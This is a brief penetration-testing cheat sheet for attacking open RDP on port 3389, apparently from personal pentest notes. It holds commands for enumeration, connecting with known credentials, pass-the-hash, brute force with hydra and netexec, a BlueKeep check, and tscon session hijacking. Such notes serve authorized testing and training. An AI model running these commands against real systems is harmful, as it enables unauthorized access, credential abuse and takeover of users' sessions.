# 🖥️ Port 3389 — RDP is Open

> RDP (Remote Desktop Protocol) — if you have valid credentials, you get full GUI access.

---

## Step 1: Nmap Scripts
```bash
nmap -sC -sV -p3389 <TARGET>
nmap --script rdp-ntlm-info,rdp-enum-encryption -p3389 <TARGET>
```

## Step 2: Connect with Known Credentials
```bash
xfreerdp /v:<TARGET> /u:<USER> /p:<PASS> /dynamic-resolution /cert-ignore
rdesktop <TARGET> -u <USER> -p <PASS>

# Pass-the-Hash (if restricted desktop is disabled)
xfreerdp /v:<TARGET> /u:<USER> /pth:<NTLM_HASH> /cert-ignore
```

## Step 3: Brute Force
```bash
hydra -L users.txt -P passwords.txt rdp://<TARGET> -t 1
netexec rdp <TARGET> -u users.txt -p passwords.txt
```

## Step 4: Check for BlueKeep (CVE-2019-0708)
```bash
nmap --script rdp-vuln-ms12-020 -p3389 <TARGET>
# Metasploit: auxiliary/scanner/rdp/cve_2019_0708_bluekeep
```

## Step 5: Session Hijacking
If you have SYSTEM access on a Windows box with active RDP sessions:
```bash
# List sessions
query user
# Hijack session (as SYSTEM)
tscon <SESSION_ID> /dest:console
```

> 📖 **Detailed notes:** [[RDP|Pentest-Notes-Protocols-And-Services-Port-3389-Or-Rdp]]
